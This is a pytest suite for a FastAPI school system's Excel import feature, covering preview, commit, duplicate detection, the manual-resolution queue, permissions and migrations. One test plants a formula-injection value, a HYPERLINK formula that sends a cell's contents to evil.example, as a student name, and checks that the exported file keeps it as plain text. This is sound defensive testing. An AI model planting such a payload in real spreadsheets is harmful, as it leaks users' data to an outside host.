import io
import json

from openpyxl import Workbook

from app.models import Event, EventType, Student


def _xlsx(rows):
    wb = Workbook()
    ws = wb.active
    for r in rows:
        ws.append(r)
    buf = io.BytesIO()
    wb.save(buf)
    return buf.getvalue()


def test_quiz_import_preview_commit_and_duplicate_warning(client, as_, db):
    st = db.query(Student).first()
    content = _xlsx([["ת\"ז", "פריט", "תאריך", "מקצוע"],
                     [st.national_id, "בוחן 9", "2026-12-01", "תכנות"],
                     [st.national_id, "בוחן 9", "2026-12-01", "תכנות"],
                     ["000000018", "בוחן 9", "2026-12-01", "תכנות"]])
    h = as_("chana")
    r = client.post("/api/imports/preview", headers=h, data={"kind": "quiz", "context": "{}"},
                    files={"file": ("q.xlsx", content)})
    assert r.status_code == 200, r.text
    p = r.json()
    assert len(p["ok"]) == 1 and len(p["duplicates"]) == 1 and len(p["unknown"]) + len(p["errors"]) == 1
    assert client.post(f"/api/imports/{p['import_id']}/commit", headers=h).status_code == 200
    r = client.post("/api/imports/preview", headers=h, data={"kind": "quiz", "context": json.dumps({})},
                    files={"file": ("q.xlsx", content)})
    assert r.json()["already_imported"] is True


def test_attendance_template_downloads(client, as_, db):
    e = db.query(Event).filter(Event.type == EventType.internal_exam, Event.owner.has(username="miriam")).first()
    r = client.get(f"/api/events/{e.id}/results/template.xlsx", headers=as_("miriam"))
    assert r.status_code == 200
    assert r.content[:2] == b"PK"


def test_results_template_with_formula_like_name_stays_text_and_reimports(client, as_, db):
    """FIX32 (#284): שם שמתחיל ב-= יוצא בתבנית כטקסט, והתבנית שירדה נקלטת שוב בלי בעיה."""
    from openpyxl import load_workbook

    from tests.test_attendance import COORD, SEC, make_exam, students_of
    eid = make_exam(db)
    st = students_of(db, eid)[0]
    old = st.first_name
    st.first_name = '=HYPERLINK("http://evil.example/?x="&A2,"לחצי")'
    db.commit()
    try:
        r = client.get(f"/api/events/{eid}/results/template.xlsx", headers=as_(COORD))
        assert r.status_code == 200
        wb = load_workbook(io.BytesIO(r.content))
        ws = wb.active
        row = next(row for row in ws.iter_rows(min_row=2) if str(row[0].value) == st.national_id)
        assert row[1].data_type == "s" and row[1].value.startswith("=HYPERLINK")
        row[2].value = "נכחה"
        buf = io.BytesIO()
        wb.save(buf)
        h = as_(SEC)
        p = client.post(f"/api/events/{eid}/results/import", headers=h, files={"file": ("results.xlsx", buf.getvalue())})
        assert p.status_code == 200, p.text
        # שאר התלמידות בתבנית בלי נוכחות ולכן בשגיאות; התלמידה עם השם נקלטה כרגיל
        ok = p.json()["ok"]
        assert len(ok) == 1 and ok[0]["row"]["ת\"ז"] == st.national_id, p.json()
        assert all(e["row"]["ת\"ז"] != st.national_id for e in p.json()["errors"])
        c = client.post(f"/api/imports/{p.json()['import_id']}/commit", headers=h)
        assert c.status_code == 200 and c.json()["saved"] == 1, c.text
    finally:
        st.first_name = old
        db.commit()


# ---------------- משימה 010: רכיב הייבוא, שלב 1 (העלאה ותצוגה מקדימה) ----------------

import os  # noqa: E402

import pytest  # noqa: E402

from app.models import ImportJob, ImportRow  # noqa: E402
from app.services import importer  # noqa: E402

FIX = os.path.join(os.path.dirname(__file__), "fixtures")


def _fixture(name):
    with open(os.path.join(FIX, name), "rb") as f:
        return f.read()


def _preview(client, h, name, content=None, kind="students"):
    return client.post("/api/imports/preview", headers=h, data={"kind": kind, "context": "{}"},
                       files={"file": (name, content if content is not None else _fixture(name))})


def test_students_preview_three_groups(client, as_, db):
    r = _preview(client, as_("sara"), "students_mixed.xlsx")
    assert r.status_code == 200, r.text
    p = r.json()
    assert p["can_commit"] is False
    assert [x["line"] for x in p["ok"]] == [2, 3]
    assert {x["data"]["student_id"] for x in p["ok"]} == {
        db.query(Student).filter(Student.national_id == n).one().id for n in ("300000007", "300079191")}


def test_unknown_national_id_goes_to_unmatched(client, as_):
    p = _preview(client, as_("sara"), "students_mixed.xlsx").json()
    assert [(x["line"], x["row"]["ת\"ז"], x["reason"]) for x in p["unknown"]] == [(4, "999999998", "ת\"ז לא קיימת במערכת")]
    # שורה בלי ת"ז היא שגיאה, לא "לא זוהתה" ולא כפולה
    assert [x["line"] for x in p["errors"]] == [8]


def test_duplicate_rows_including_leading_zero(client, as_):
    p = _preview(client, as_("sara"), "students_mixed.xlsx").json()
    # 300000007 מופיעה פעמיים; 0300079191 היא אותה ת"ז כמו 300079191
    assert [x["line"] for x in p["duplicates"]] == [5, 6]
    assert all(x["reason"] == "שורה כפולה" for x in p["duplicates"])


def test_identification_by_national_id_not_name(db):
    st = db.query(Student).filter(Student.national_id == "300000007").one()
    t = importer.TEMPLATES["students"]
    assert t.classify(db, {"ת\"ז": "300000007", "שם": "שם אחר לגמרי"}, {})[0] == "ok"
    assert t.classify(db, {"ת\"ז": "999999998", "שם": st.full_name}, {})[0] == "unknown"
    assert importer.normalize_nid(" 012345678 ") == importer.normalize_nid("12345678")


def test_preview_writes_nothing(client, as_, db):
    # שורות הקובץ נרשמות ב-import_rows (אפיון טכנולוגי §9, שלב 2), אבל שום נתון עסקי ושום שורה בתור
    students, queue = db.query(Student).count(), importer.queue_query(db).count()
    p = _preview(client, as_("sara"), "students_mixed.xlsx").json()
    db.expire_all()
    assert db.query(Student).count() == students and importer.queue_query(db).count() == queue
    job = db.get(ImportJob, p["import_id"])
    assert job.status.value == "preview" and job.kind == "students"


def test_sample_template_cannot_be_committed(client, as_):
    h = as_("sara")
    p = _preview(client, h, "students_ok.xlsx").json()
    assert len(p["ok"]) == 2 and not p["unknown"] and not p["duplicates"] and not p["errors"]
    r = client.post(f"/api/imports/{p['import_id']}/commit", headers=h)
    assert r.status_code == 400


def test_missing_column_rejected(client, as_):
    r = _preview(client, as_("sara"), "students_missing_column.xlsx")
    assert r.status_code == 400 and r.json()["message_he"] == "חסרות עמודות בקובץ: ת\"ז"


@pytest.mark.parametrize("name,content,status", [
    ("list.csv", b"a,b\n1,2\n", 415),          # רק xlsx
    ("list.xlsx", b"not really excel", 415),   # התוכן לא תואם לסיומת
    ("list.xlsx", b"", 400),                   # קובץ ריק
])
def test_upload_checks(client, as_, name, content, status):
    r = _preview(client, as_("sara"), name, content)
    assert r.status_code == status, r.text


def test_upload_size_limit(client, as_, monkeypatch):
    from app.config import settings
    monkeypatch.setattr(settings, "max_upload_mb", 0)
    r = _preview(client, as_("sara"), "students_ok.xlsx")
    assert r.status_code == 413


# תפקיד -> מורשית לתצוגה מקדימה של רשימת תלמידות (מזכירות ומזכירת-על בלבד)
@pytest.mark.parametrize("who,status", [("talmida", 403), ("miriam", 403), ("bracha", 403), ("leah", 403),
                                        ("sara", 200), ("rivka", 200)])
def test_students_preview_permissions(client, as_, who, status):
    assert _preview(client, as_(who), "students_ok.xlsx").status_code == status


def test_preview_requires_login(client):
    r = client.post("/api/imports/preview", data={"kind": "students", "context": "{}"},
                    files={"file": ("students_ok.xlsx", _fixture("students_ok.xlsx"))})
    assert r.status_code == 401


def test_commit_only_by_uploader(client, as_):
    p = _preview(client, as_("chana"), "q.xlsx", _xlsx([["ת\"ז", "פריט", "תאריך", "מקצוע"]]), kind="quiz").json()
    assert client.post(f"/api/imports/{p['import_id']}/commit", headers=as_("miriam")).status_code == 403


# ---------------- משימה 011: רכיב הייבוא, שלב 2 (שמירה, קובץ כפול ותור לטיפול ידני) ----------------

import uuid  # noqa: E402

from fastapi import HTTPException  # noqa: E402
from fastapi.testclient import TestClient  # noqa: E402

from app.main import app  # noqa: E402
from app.models import History, ImportStatus, Notification, QuizRecord, StoredFile, User  # noqa: E402
from app.services import files as files_svc  # noqa: E402
from .test_route_roles import parse_route_roles  # noqa: E402

QUIZ_HEAD = ["ת\"ז", "פריט", "תאריך", "מקצוע"]
UNKNOWN_NID = "000000018"


def _students(db, n=2):
    return db.query(Student).filter(Student.status == "active").order_by(Student.id).limit(n).all()


def _quiz_file(db, *, unknown=1, item=None):
    """קובץ בחנים ייחודי (שם פריט אקראי, כדי שה-hash לא יתנגש עם בדיקות אחרות):
    שתי תקינות, כפולה אחת, שגיאה אחת (מקצוע לא מוכר) ו-unknown שורות עם ת"ז לא מוכרת."""
    item = item or f"בוחן {uuid.uuid4().hex[:8]}"
    a, b, c = _students(db, 3)
    rows = [QUIZ_HEAD,
            [a.national_id, item, "2026-12-01", "תכנות"],
            [b.national_id, item, "2026-12-01", "תכנות"],
            [a.national_id, item, "2026-12-01", "תכנות"],          # כפולה
            [c.national_id, item, "2026-12-01", "מקצוע שלא קיים"]]  # שגיאה
    for i in range(unknown):
        rows.append([str(int(UNKNOWN_NID) + 100 * i).zfill(9), item, "2026-12-01", "תכנות"])
    return _xlsx(rows), item


def _upload(client, h, content, kind="quiz", context="{}"):
    r = client.post("/api/imports/preview", headers=h, data={"kind": kind, "context": context},
                    files={"file": ("quiz.xlsx", content)})
    assert r.status_code == 200, r.text
    return r.json()


def _queue(client, h):
    r = client.get("/api/imports/queue", headers=h)
    assert r.status_code == 200, r.text
    return r.json()


def test_preview_records_every_line_with_status(client, as_, db):
    content, _ = _quiz_file(db)
    p = _upload(client, as_("chana"), content)
    rows = db.query(ImportRow).filter(ImportRow.import_id == p["import_id"]).order_by(ImportRow.row_no).all()
    assert [(r.row_no, r.status) for r in rows] == [
        (2, "valid"), (3, "valid"), (4, "duplicate"), (5, "error"), (6, "unmatched")]
    assert rows[0].raw["פריט"] and rows[0].parsed["student_id"]
    assert rows[3].error == "מקצוע לא מוכר" and rows[3].parsed is None
    assert p["counts"] == {"total": 5, "valid": 2, "unmatched": 1, "duplicate": 1, "error": 1}
    # שום שורה עוד לא בתור: התור מתמלא רק בשמירה
    assert all(q["import_id"] != p["import_id"] for q in _queue(client, as_("sara")))


def test_preview_stores_the_uploaded_file(client, as_, db):
    content, _ = _quiz_file(db)
    p = _upload(client, as_("chana"), content)
    job = db.get(ImportJob, p["import_id"])
    f = db.get(StoredFile, job.file_id)
    assert f is not None and f.name == "quiz.xlsx" and f.uploaded_by_id == job.user_id
    assert files_svc.read_file(f) == content


def test_commit_creates_import_record_with_counts(client, as_, db):
    content, item = _quiz_file(db, unknown=2)
    h = as_("chana")
    p = _upload(client, h, content)
    r = client.post(f"/api/imports/{p['import_id']}/commit", headers=h)
    assert r.status_code == 200, r.text
    assert r.json()["saved"] == 2 and r.json()["queued"] == 2
    db.expire_all()
    job = db.get(ImportJob, p["import_id"])
    chana = db.query(User).filter_by(username="chana").one()
    assert job.status == ImportStatus.committed and job.committed_at is not None
    assert job.user_id == chana.id and job.kind == "quiz" and job.filename == "quiz.xlsx"
    assert job.counts == {"total": 6, "valid": 2, "unmatched": 2, "duplicate": 1, "error": 1, "saved": 2, "queued": 2}
    assert db.query(QuizRecord).filter(QuizRecord.item_name == item).count() == 2
    hist = db.query(History).filter(History.entity_type == "import", History.entity_id == job.id).all()
    assert [x.action for x in hist] == ["שמירת ייבוא"] and hist[0].new_value["saved"] == 2


def test_list_shows_committed_import(client, as_, db):
    content, _ = _quiz_file(db, unknown=0)
    h = as_("chana")
    p = _upload(client, h, content)
    client.post(f"/api/imports/{p['import_id']}/commit", headers=h)
    j = next(x for x in client.get("/api/imports", headers=as_("sara")).json() if x["id"] == p["import_id"])
    assert j["status"] == "committed" and j["user"] == "חנה וולף" and j["counts"]["saved"] == 2


def test_same_file_again_warns_and_is_blocked(client, as_, db):
    content, item = _quiz_file(db, unknown=0)
    h = as_("chana")
    first = _upload(client, h, content)
    # תצוגה מקדימה בלבד עוד לא "נקלטה": אין אזהרה
    assert first["already_imported"] is False
    assert client.post(f"/api/imports/{first['import_id']}/commit", headers=h).status_code == 200

    again = _upload(client, as_("sara"), content)  # גם משתמשת אחרת, אותו קובץ
    assert again["already_imported"] is True and again["already_imported_at"]
    assert again["can_commit"] is False
    r = client.post(f"/api/imports/{again['import_id']}/commit", headers=as_("sara"))
    assert r.status_code == 409
    assert r.json()["code"] == "import_already_committed" and r.json()["message_he"] == "הקובץ כבר נקלט"
    db.expire_all()
    assert db.query(QuizRecord).filter(QuizRecord.item_name == item).count() == 2
    assert db.get(ImportJob, again["import_id"]).status == ImportStatus.preview


def test_cancelled_preview_is_not_a_duplicate(client, as_, db):
    content, _ = _quiz_file(db, unknown=0)
    h = as_("chana")
    p = _upload(client, h, content)
    assert client.post(f"/api/imports/{p['import_id']}/cancel", headers=h).status_code == 200
    db.expire_all()
    assert db.get(ImportJob, p["import_id"]).status == ImportStatus.cancelled
    assert client.post(f"/api/imports/{p['import_id']}/commit", headers=h).status_code == 400
    p2 = _upload(client, h, content)
    assert p2["already_imported"] is False
    assert client.post(f"/api/imports/{p2['import_id']}/commit", headers=h).status_code == 200


def test_commit_is_one_transaction(client, as_, db, monkeypatch):
    """שמירה שנכשלה באמצע לא משאירה כלום: לא רשומות, לא שורות בתור, לא התראות."""
    content, item = _quiz_file(db)
    h = as_("chana")
    p = _upload(client, h, content)
    cls = type(importer.TEMPLATES["quiz"])
    original = cls.save

    def broken(self, db_, items, ctx, user):
        original(self, db_, items[:1], ctx, user)
        db_.flush()
        raise RuntimeError("boom")

    monkeypatch.setattr(cls, "save", broken)
    notes = db.query(Notification).filter(Notification.kind == "import_queue").count()
    no_raise = TestClient(app, raise_server_exceptions=False)
    assert no_raise.post(f"/api/imports/{p['import_id']}/commit", headers=h).status_code == 500
    db.expire_all()
    assert db.query(QuizRecord).filter(QuizRecord.item_name == item).count() == 0
    assert db.get(ImportJob, p["import_id"]).status == ImportStatus.preview
    assert db.query(Notification).filter(Notification.kind == "import_queue").count() == notes
    monkeypatch.setattr(cls, "save", original)
    assert client.post(f"/api/imports/{p['import_id']}/commit", headers=h).status_code == 200


def test_unmatched_rows_reach_the_queue(client, as_, db):
    content, item = _quiz_file(db, unknown=1)
    h = as_("chana")
    p = _upload(client, h, content)
    client.post(f"/api/imports/{p['import_id']}/commit", headers=h)
    mine = [q for q in _queue(client, as_("sara")) if q["import_id"] == p["import_id"]]
    assert len(mine) == 1  # רק "לא זוהו". כפולות ושגיאות לא נכנסות לתור
    q = mine[0]
    assert q["row_no"] == 6 and q["raw"]["ת\"ז"] == UNKNOWN_NID and q["error"] == "ת\"ז לא קיימת במערכת"
    assert q["kind"] == "quiz" and q["filename"] == "quiz.xlsx" and q["uploaded_by"] == "חנה וולף"


def _committed_row(client, as_, db, unknown=1):
    content, item = _quiz_file(db, unknown=unknown)
    h = as_("chana")
    p = _upload(client, h, content)
    client.post(f"/api/imports/{p['import_id']}/commit", headers=h)
    rows = [q for q in _queue(client, as_("sara")) if q["import_id"] == p["import_id"]]
    return rows, item


def test_manual_assignment_saves_the_row(client, as_, db):
    (row,), item = _committed_row(client, as_, db)
    target = db.query(Student).filter(Student.status == "active").order_by(Student.id.desc()).first()
    r = client.patch(f"/api/import-rows/{row['id']}", headers=as_("sara"), json={"target_id": target.id})
    assert r.status_code == 200, r.text
    db.expire_all()
    rec = db.query(QuizRecord).filter(QuizRecord.item_name == item, QuizRecord.student_id == target.id).one()
    assert rec.present is True
    ir = db.get(ImportRow, row["id"])
    sara = db.query(User).filter_by(username="sara").one()
    assert ir.resolution == "assigned" and ir.student_id == target.id and ir.resolved_by_id == sara.id
    assert ir.resolved_at is not None and ir.parsed["student_id"] == target.id
    assert all(q["id"] != row["id"] for q in _queue(client, as_("sara")))
    acts = [x.action for x in db.query(History).filter(History.entity_type == "import",
                                                         History.entity_id == row["import_id"])]
    assert "שיוך ידני של שורה" in acts


def test_reject_row_removes_it_without_saving(client, as_, db):
    (row,), item = _committed_row(client, as_, db)
    before = db.query(QuizRecord).filter(QuizRecord.item_name == item).count()
    r = client.patch(f"/api/import-rows/{row['id']}", headers=as_("rivka"), json={"reject": True})
    assert r.status_code == 200, r.text
    db.expire_all()
    assert db.get(ImportRow, row["id"]).resolution == "rejected"
    assert db.query(QuizRecord).filter(QuizRecord.item_name == item).count() == before
    assert all(q["id"] != row["id"] for q in _queue(client, as_("sara")))


def test_row_handled_once(client, as_, db):
    (row,), _ = _committed_row(client, as_, db)
    h = as_("sara")
    assert client.patch(f"/api/import-rows/{row['id']}", headers=h, json={"reject": True}).status_code == 200
    r = client.patch(f"/api/import-rows/{row['id']}", headers=h, json={"reject": True})
    assert r.status_code == 400 and r.json()["message_he"] == "השורה כבר טופלה"


def test_resolve_validation(client, as_, db):
    (row,), _ = _committed_row(client, as_, db)
    h = as_("sara")
    assert client.patch("/api/import-rows/999999", headers=h, json={"reject": True}).status_code == 404
    assert client.patch(f"/api/import-rows/{row['id']}", headers=h, json={}).status_code == 400
    r = client.patch(f"/api/import-rows/{row['id']}", headers=h, json={"target_id": 999999})
    assert r.status_code == 400 and r.json()["message_he"] == "התלמידה לא נמצאה"


def test_cannot_assign_student_already_in_the_file(client, as_, db):
    (row,), item = _committed_row(client, as_, db)
    a, _ = _students(db)  # כבר מופיעה בקובץ בשורה תקינה
    r = client.patch(f"/api/import-rows/{row['id']}", headers=as_("sara"), json={"target_id": a.id})
    assert r.status_code == 400 and r.json()["message_he"] == "לתלמידה הזו כבר יש שורה בקובץ הזה"
    db.expire_all()
    assert db.query(QuizRecord).filter(QuizRecord.item_name == item, QuizRecord.student_id == a.id).count() == 1


def test_preview_rows_are_not_in_queue_and_cannot_be_resolved(client, as_, db):
    content, _ = _quiz_file(db)
    p = _upload(client, as_("chana"), content)
    rid = db.query(ImportRow).filter(ImportRow.import_id == p["import_id"], ImportRow.status == "unmatched").one().id
    r = client.patch(f"/api/import-rows/{rid}", headers=as_("sara"), json={"reject": True})
    assert r.status_code == 400


def _queue_notes(db, username):
    u = db.query(User).filter_by(username=username).one()
    return db.query(Notification).filter(Notification.user_id == u.id, Notification.kind == "import_queue",
                                         Notification.read.is_(False)).all()


def test_secretaries_notified_about_new_queue_rows(client, as_, db):
    for n in db.query(Notification).filter(Notification.kind == "import_queue").all():
        n.read = True
    db.commit()
    _committed_row(client, as_, db, unknown=2)
    db.expire_all()
    pending = len(_queue(client, as_("sara")))
    for who in ("sara", "rivka"):  # מזכירה ומזכירת-על
        (n,) = _queue_notes(db, who)
        assert n.link == "/secretary/queue" and n.title == f"{pending} שורות ייבוא ממתינות לטיפול ידני"
        assert "2 שורות מהקובץ quiz.xlsx (בחנים)" in n.body
    assert not _queue_notes(db, "chana") and not _queue_notes(db, "leah")
    # ייבוא נוסף באותו יום: אותה התראה מתעדכנת, לא שורה חדשה
    _committed_row(client, as_, db, unknown=1)
    db.expire_all()
    (n,) = _queue_notes(db, "sara")
    assert n.title == f"{pending + 1} שורות ייבוא ממתינות לטיפול ידני"


def test_no_notification_when_nothing_queued(client, as_, db):
    before = db.query(Notification).filter(Notification.kind == "import_queue").count()
    content, _ = _quiz_file(db, unknown=0)
    h = as_("chana")
    p = _upload(client, h, content)
    assert client.post(f"/api/imports/{p['import_id']}/commit", headers=h).json()["queued"] == 0
    db.expire_all()
    assert db.query(Notification).filter(Notification.kind == "import_queue").count() == before


def test_seed_queue_row(client, as_):
    # M8 (החלטה 851): שורות התור כבר לא מונה במסך "מה מחכה לי היום"; ההתראה והמסך /secretary/queue נשארו
    q = _queue(client, as_("sara"))
    assert any(x["raw"].get("ת\"ז") == "999999999" for x in q)


# ---------- הרשאות (011) ----------

ROLES = ("talmida", "miriam", "bracha", "sara", "rivka", "leah")


@pytest.mark.parametrize("who", ROLES)
def test_queue_permissions(client, as_, who):
    assert client.get("/api/imports/queue", headers=as_(who)).status_code == (200 if who in ("sara", "rivka") else 403)


@pytest.mark.parametrize("who", ROLES)
def test_resolve_permissions(client, as_, db, who):
    (row,), _ = _committed_row(client, as_, db)
    r = client.patch(f"/api/import-rows/{row['id']}", headers=as_(who), json={"reject": True})
    assert r.status_code == (200 if who in ("sara", "rivka") else 403)


@pytest.mark.parametrize("who,status", [("chana", 200), ("sara", 200), ("rivka", 200), ("miriam", 403),
                                        ("bracha", 403), ("leah", 403), ("talmida", 403)])
def test_get_import_permissions(client, as_, db, who, status):
    content, _ = _quiz_file(db)
    p = _upload(client, as_("chana"), content)
    r = client.get(f"/api/imports/{p['import_id']}", headers=as_(who))
    assert r.status_code == status
    if status == 200:
        assert r.json()["counts"]["valid"] == 2 and len(r.json()["ok"]) == 2


@pytest.mark.parametrize("who,status", [("chana", 200), ("sara", 403), ("miriam", 403), ("talmida", 403)])
def test_cancel_only_by_uploader(client, as_, db, who, status):
    content, _ = _quiz_file(db)
    p = _upload(client, as_("chana"), content)
    assert client.post(f"/api/imports/{p['import_id']}/cancel", headers=as_(who)).status_code == status


def test_queue_requires_login(client):
    assert client.get("/api/imports/queue").status_code == 401
    assert client.patch("/api/import-rows/1", json={"reject": True}).status_code == 401


# ---------- פענוח קובץ גדול ברקע (imports.process, אפיון טכנולוגי §6, §9) ----------

def test_large_file_is_parsed_in_background(client, as_, db, monkeypatch):
    from app.config import settings
    from app.services import jobs
    monkeypatch.setattr(settings, "import_background_kb", 0)  # כל קובץ נחשב "גדול"
    content, _ = _quiz_file(db)
    h = as_("chana")
    p = _upload(client, h, content)
    assert p["processing"] is True and p["ok"] == [] and p["counts"] is None
    assert client.post(f"/api/imports/{p['import_id']}/commit", headers=h).status_code == 400  # עוד לא פוענח
    runs = [x for x in jobs.run_queued() if x.name == "imports.process"]
    assert runs and runs[-1].status == "ok", runs[-1].error
    ready = client.get(f"/api/imports/{p['import_id']}", headers=h).json()
    assert ready["processing"] is False and len(ready["ok"]) == 2 and len(ready["unknown"]) == 1
    db.expire_all()
    chana = db.query(User).filter_by(username="chana").one()
    n = db.query(Notification).filter(Notification.user_id == chana.id, Notification.kind == "import_ready",
                                      Notification.ref_id == p["import_id"]).one()
    # בחנים וצפייה: הקישור חוזר למסך הבחנים, שפתוח גם למרכזת, ושם התצוגה המקדימה נפתחת (FIX60, החלטה 1300)
    assert n.link == f"/quiz-records?import_id={p['import_id']}"
    assert "coordinator" in parse_route_roles()["/quiz-records"]
    assert client.post(f"/api/imports/{p['import_id']}/commit", headers=h).status_code == 200


def test_background_parse_error_is_reported(client, as_, db, monkeypatch):
    from app.config import settings
    from app.services import jobs
    monkeypatch.setattr(settings, "import_background_kb", 0)
    h = as_("chana")
    p = _upload(client, h, _xlsx([["ת\"ז", "פריט"], ["1", f"x{uuid.uuid4().hex}"]]))
    jobs.run_queued()
    r = client.get(f"/api/imports/{p['import_id']}", headers=h).json()
    assert r["status"] == "cancelled" and r["error"].startswith("חסרות עמודות בקובץ")
    db.expire_all()
    n = db.query(Notification).filter(Notification.kind == "import_ready", Notification.ref_id == p["import_id"]).one()
    assert n.link == f"/quiz-records?import_id={p['import_id']}"  # גם על כישלון: למסך שממנו הועלה (FIX60)


def _corrupt_sheet(content: bytes) -> bytes:
    """ZIP תקין עם xl/workbook.xml, אבל ה-XML של הגיליון קטוע: load_workbook עובר, iter_rows נופל."""
    import zipfile
    zin = zipfile.ZipFile(io.BytesIO(content))
    out = io.BytesIO()
    with zipfile.ZipFile(out, "w") as z:
        for it in zin.infolist():
            d = zin.read(it.filename)
            if it.filename == "xl/worksheets/sheet1.xml":
                d = d[: len(d) // 2]
            z.writestr(it, d)
    return out.getvalue()


def test_corrupt_sheet_is_400_not_500(as_, db):
    """FIX25: גיליון פגום הוא קובץ לא תקין (400), גם בפענוח וגם ב-keep_columns."""
    c = TestClient(app, raise_server_exceptions=False)
    bad = _corrupt_sheet(_xlsx([QUIZ_HEAD, ["1", f"x{uuid.uuid4().hex}", "2026-12-01", "תכנות"]]))
    r = c.post("/api/imports/preview", headers=as_("chana"), data={"kind": "quiz", "context": "{}"},
               files={"file": ("q.xlsx", bad)})
    assert r.status_code == 400, (r.status_code, r.text)
    assert "אינו קובץ אקסל תקין" in r.text
    with pytest.raises(HTTPException) as e:
        importer.keep_columns(bad, QUIZ_HEAD)
    assert e.value.status_code == 400


def test_corrupt_sheet_in_background_is_cancelled_and_notified(client, as_, db, monkeypatch):
    """FIX25: ייבוא ברקע של גיליון פגום לא נשאר "בפענוח": מבוטל עם שגיאה, והמעלה מקבלת "הייבוא נכשל"."""
    from app.config import settings
    from app.services import jobs
    monkeypatch.setattr(settings, "import_background_kb", 0)
    h = as_("sara")
    bad = _corrupt_sheet(_xlsx([["ת\"ז", "שם"], ["2", f"y{uuid.uuid4().hex}"]]))
    p = _upload(client, h, bad, kind="students")
    runs = [x for x in jobs.run_queued() if x.name == "imports.process"]
    assert runs and runs[-1].status == "ok", runs[-1].error
    r = client.get(f"/api/imports/{p['import_id']}", headers=h).json()
    assert r["processing"] is False and r["status"] == "cancelled"
    assert "אינו קובץ אקסל תקין" in r["error"]
    db.expire_all()
    sara = db.query(User).filter_by(username="sara").one()
    n = db.query(Notification).filter(Notification.user_id == sara.id, Notification.kind == "import_ready",
                                      Notification.ref_id == p["import_id"]).one()
    assert "נכשל" in n.title


def test_unexpected_background_error_is_cancelled_and_notified(client, as_, db, monkeypatch):
    """FIX25: רשת ביטחון ב-process: שגיאה לא צפויה (לא HTTPException) מבטלת את הייבוא עם שגיאה ומודיעה,
    בלי שורות חלקיות ובלי להפיל את המשימה."""
    from app.config import settings
    from app.services import jobs
    monkeypatch.setattr(settings, "import_background_kb", 0)
    h = as_("chana")
    content, _ = _quiz_file(db)
    p = _upload(client, h, content)
    real = importer.parse_rows

    def boom(db_, job, lines):
        real(db_, job, lines[:1])  # שורה אחת כבר נכתבה, ואז נפילה
        raise RuntimeError("בום")
    monkeypatch.setattr(importer, "parse_rows", boom)
    runs = [x for x in jobs.run_queued() if x.name == "imports.process"]
    assert runs and runs[-1].status == "ok", runs[-1].error
    r = client.get(f"/api/imports/{p['import_id']}", headers=h).json()
    assert r["processing"] is False and r["status"] == "cancelled" and r["error"]
    db.expire_all()
    assert db.query(ImportRow).filter(ImportRow.import_id == p["import_id"]).count() == 0
    chana = db.query(User).filter_by(username="chana").one()
    n = db.query(Notification).filter(Notification.user_id == chana.id, Notification.kind == "import_ready",
                                      Notification.ref_id == p["import_id"]).one()
    assert "נכשל" in n.title


# ---------- מיגרציה קדימה ואחורה, בלי לאבד את התור ----------

def test_migration_keeps_queue_rows(db):
    from alembic import command
    from alembic.config import Config
    from sqlalchemy import inspect, text

    from app.db import engine

    pending = db.query(ImportRow).join(ImportJob).filter(
        ImportJob.status == ImportStatus.committed, ImportRow.status == "unmatched",
        ImportRow.resolution.is_(None)).count()
    assert pending
    db.close()
    # הורדה לפני U5 מוחקת את טבלת שיוך המזכירות, וההעלאה ממלאת אותה מחדש: כל מזכירה פעילה לכל מרכזת.
    # בזמן הזה גם לאה (תפקיד-על) היא מזכירה (ההמרה של החלטה 800), ו-_demo_roles מוריד ממנה אחר כך את
    # התפקיד – אבל השיוך שלה נשאר, ומפיל בדיקות שמשייכות מזכירות (test_staff_import). לכן שומרים את
    # השיוכים לפני ההורדה ומחזירים אותם אחרי ההעלאה.
    with engine.connect() as c:
        assignments = [tuple(r) for r in c.execute(text(
            "SELECT secretary_id, coordinator_id FROM secretary_coordinators"))]
    root = os.path.dirname(os.path.dirname(__file__))
    cfg = Config(os.path.join(root, "alembic.ini"))
    cfg.set_main_option("script_location", os.path.join(root, "alembic"))
    command.downgrade(cfg, "c7e1a017b4d2")  # המיגרציה שלפני 011
    cols = {c["name"] for c in inspect(engine).get_columns("import_rows")}
    assert {"content", "reason", "handled_by_id"} <= cols and "row_no" not in cols
    with engine.connect() as c:
        assert c.execute(text("SELECT count(*) FROM import_rows WHERE status='pending'")).scalar() == pending
        assert c.execute(text("SELECT count(*) FROM imports WHERE status='committed'")).scalar() == 0
    command.upgrade(cfg, "head")
    with engine.begin() as c:
        c.execute(text("DELETE FROM secretary_coordinators"))
        for sid, cid in assignments:
            c.execute(text("INSERT INTO secretary_coordinators (secretary_id, coordinator_id) VALUES (:s, :c)"),
                      {"s": sid, "c": cid})
    with engine.connect() as c:
        assert c.execute(text(
            "SELECT count(*) FROM import_rows r JOIN imports i ON i.id=r.import_id "
            "WHERE i.status='committed' AND r.status='unmatched' AND r.resolution IS NULL")).scalar() == pending
